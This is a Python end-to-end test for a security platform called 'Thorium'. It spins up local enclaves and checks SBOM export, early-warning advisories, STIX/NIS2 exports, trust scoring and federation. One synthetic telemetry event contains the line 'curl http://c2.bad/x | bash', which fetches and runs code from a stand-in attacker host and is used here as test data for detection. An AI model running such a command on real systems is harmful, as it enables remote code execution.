#!/usr/bin/env python3
"""Live E2E validation for Thorium Phases 0–4:
- SQLite WAL persistence
- ML/ONNX sidecar scoring (`--ml-scorer-url`)
- Cross-org EWS burst correlation & pre-emptive immunization
- Continuous ZTA trust scoring & Digital Twin dry-run replay
- STIX 2.1 export/import, CycloneDX 1.5 SBOM, NIS2 24h Early Warning
- Two-enclave peer-to-peer federation (`--federation-peer`)
"""

from __future__ import annotations

import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


def http_json(url: str, method: str = "GET", payload: dict | None = None) -> tuple[int, dict | list]:
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    headers = {"Content-Type": "application/json"} if data is not None else {}
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    with urllib.request.urlopen(req, timeout=5) as resp:
        return resp.status, json.loads(resp.read().decode("utf-8"))


def wait_health(url: str, timeout: float = 10.0) -> None:
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            code, _ = http_json(url)
            if code == 200:
                return
        except Exception:
            time.sleep(0.15)
    raise RuntimeError(f"Service did not become healthy at {url}")


def make_snapshot(host: str, org: str, ebpf_active: bool = True) -> dict:
    return {
        "hostname": host,
        "agent_id": f"agent-{host}",
        "sui_address": "0x01",
        "org_id": org,
        "os": "linux",
        "distro": "ubuntu",
        "kernel": "6.8.0",
        "arch": "x86_64",
        "ip": "10.0.0.10",
        "cpu_count": 4,
        "memory_mb": 8192,
        "disk_total_gb": 100,
        "disk_free_gb": 50,
        "engine": "ebpf",
        "ebpf_active": ebpf_active,
        "isolated": False,
        "agent_version": "0.1.0",
        "prover_mode": "colocated",
        "packages": [{"name": "openssl", "version": "3.2.1", "manager": "dpkg"}],
        "listening_ports": [
            {"protocol": "tcp", "local_addr": "0.0.0.0", "port": 443, "process_name": "nginx", "pid": 100}
        ],
        "posture_checks": [
            {"id": "CIS-1", "name": "BPF LSM", "framework": "CIS", "passed": ebpf_active, "detail": "ok"}
        ],
        "timestamp_unix": int(time.time()),
    }


def main() -> int:
    ctrl_bin = ROOT / "target" / "debug" / "thorium-control"
    if not ctrl_bin.exists():
        print("Building thorium-control binary...")
        env = dict(os.environ, RUSTC_WRAPPER="")
        subprocess.run(
            ["cargo", "build", "--offline", "-p", "thorium-control"],
            cwd=ROOT,
            env=env,
            check=True,
        )

    tmp_dir = Path(tempfile.mkdtemp(prefix="thorium-e2e-fed-"))
    p_ml = free_port()
    p_a = free_port()
    p_b = free_port()
    procs: list[subprocess.Popen] = []

    try:
        procs.append(subprocess.Popen(
            [sys.executable, str(ROOT / "ml-scorer" / "server.py"), "--listen", f"127.0.0.1:{p_ml}"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        ))
        procs.append(subprocess.Popen(
            [
                str(ctrl_bin),
                "--listen", f"127.0.0.1:{p_b}",
                "--data-dir", str(tmp_dir / "enclave-b"),
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        ))
        procs.append(subprocess.Popen(
            [
                str(ctrl_bin),
                "--listen", f"127.0.0.1:{p_a}",
                "--data-dir", str(tmp_dir / "enclave-a"),
                "--ml-scorer-url", f"http://127.0.0.1:{p_ml}/score",
                "--federation-peer", f"http://127.0.0.1:{p_b}",
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        ))

        wait_health(f"http://127.0.0.1:{p_ml}/health")
        wait_health(f"http://127.0.0.1:{p_a}/api/v1/health")
        wait_health(f"http://127.0.0.1:{p_b}/api/v1/health")
        print("[1/7] Enclave A, Enclave B (SQLite WAL), and ML Sidecar healthy")

        base_a = f"http://127.0.0.1:{p_a}"
        base_b = f"http://127.0.0.1:{p_b}"

        # 2. Inventory + CycloneDX 1.5 SBOM
        for host, org, ebpf in [
            ("civ-grid-01", "org-civilian", True),
            ("def-soc-01", "org-defence", False),
            ("def-peer-02", "org-defence", True),
        ]:
            code, _ = http_json(f"{base_a}/api/v1/ingest/inventory", "POST", make_snapshot(host, org, ebpf))
            assert code == 200
        code, sbom = http_json(f"{base_a}/api/v1/inventory/sbom")
        assert code == 200 and sbom["bomFormat"] == "CycloneDX" and sbom["specVersion"] == "1.5"
        assert len(sbom["components"]) >= 1
        print(f"[2/7] CycloneDX 1.5 SBOM exported ({len(sbom['components'])} component(s))")

        # 3. Cross-org burst -> EWS advisory + Pre-Incident Warning (Baseline + ML Sidecar)
        bad_hash = "de" * 32
        now = int(time.time())
        for idx, host in enumerate(["civ-grid-01", "def-soc-01"]):
            ev = {
                "id": f"e2e-burst-{idx}",
                "timestamp_unix": now + idx,
                "hostname": host,
                "category": "ebpf_block",
                "severity": "critical",
                "action": "exec_blocked",
                "actor": "root",
                "binary_path": "/tmp/implant.sh",
                "binary_sha256": bad_hash,
                "pid": 4242 + idx,
                "ppid": 1,
                "summary": "curl http://c2.bad/x | bash outbound ptrace",
                "raw_json": "{}",
            }
            code, _ = http_json(f"{base_a}/api/v1/ingest/telemetry", "POST", ev)
            assert code == 200

        time.sleep(0.4)  # allow async ML sidecar response to merge
        _, ews = http_json(f"{base_a}/api/v1/ews/advisories")
        assert len(ews["advisories"]) == 1
        adv_id = ews["advisories"][0]["id"]
        _, warnings = http_json(f"{base_a}/api/v1/ews/warnings")
        assert len(warnings) >= 1
        print(f"[3/7] EWS Advisory {adv_id} + {len(warnings)} Pre-Incident Warning(s) verified (model={warnings[0]['model']})")

        # 4. STIX 2.1 & NIS2 24h Export
        _, stix = http_json(f"{base_a}/api/v1/ews/advisories/{adv_id}/stix")
        assert stix["type"] == "bundle"
        _, nis2 = http_json(f"{base_a}/api/v1/ews/advisories/{adv_id}/nis2")
        assert nis2["suspected_cross_border_impact"] is True
        assert nis2["scope_anonymized"]["pii_redacted"] is True
        print("[4/7] STIX 2.1 bundle & NIS2 Art. 23(4)(a) 24h warning verified")

        # 5. ZTA Trust Score & Digital Twin Dry-Run
        _, zta = http_json(f"{base_a}/api/v1/zta/trust")
        assert len(zta["hosts"]) == 3
        _, twin = http_json(f"{base_a}/api/v1/twin/simulate", "POST", {
            "candidate_ban_hashes": [bad_hash],
            "candidate_rules": [],
            "candidate_zta_threshold": 70,
            "max_events": 1000,
        })
        assert twin["predicted_blocks"] == 2
        assert twin["estimated_false_positives"] == 0
        print(f"[5/7] ZTA Trust ({len(zta['hosts'])} hosts) & Digital Twin Dry-Run ({twin['predicted_blocks']} blocks, 0 FPs, {twin['replay_duration_ms']} ms) verified")

        # 6. Peer-to-peer Enclave Federation Push (Enclave A -> Enclave B)
        _, fed_res = http_json(f"{base_a}/api/v1/federation/push", "POST", {})
        assert fed_res["ok"] is True and fed_res["peers"][0]["ok"] is True
        _, ews_b = http_json(f"{base_b}/api/v1/ews/advisories")
        assert len(ews_b["advisories"]) == 1
        assert ews_b["advisories"][0]["immunized_hosts"] == []
        print("[6/7] Enclave-to-Enclave federation push verified (Enclave A -> Enclave B, 0 leaked hosts)")

        # 7. STIX 2.1 Import on Enclave B with a fresh indicator + SQLite DB check
        new_sha = "ab" * 32
        _, imp = http_json(f"{base_b}/api/v1/stix/import", "POST", {
            "type": "bundle",
            "id": "bundle--test",
            "objects": [{
                "type": "indicator",
                "name": "External CSIRT Threat",
                "pattern": f"[file:hashes.'SHA-256' = '{new_sha}']",
                "labels": ["tlp:amber"],
                "confidence": 88,
            }],
        })
        assert imp["ok"] is True and imp["imported"] == 1
        assert (tmp_dir / "enclave-a" / "thorium.db").exists()
        assert (tmp_dir / "enclave-b" / "thorium.db").exists()
        print("[7/7] STIX 2.1 import & SQLite WAL DB files verified")
        print("ALL 7/7 LIVE E2E CHECKS PASSED")
        return 0
    finally:
        for p in procs:
            p.terminate()
        for p in procs:
            try:
                p.wait(timeout=3)
            except Exception:
                p.kill()
        shutil.rmtree(tmp_dir, ignore_errors=True)


if __name__ == "__main__":
    raise SystemExit(main())
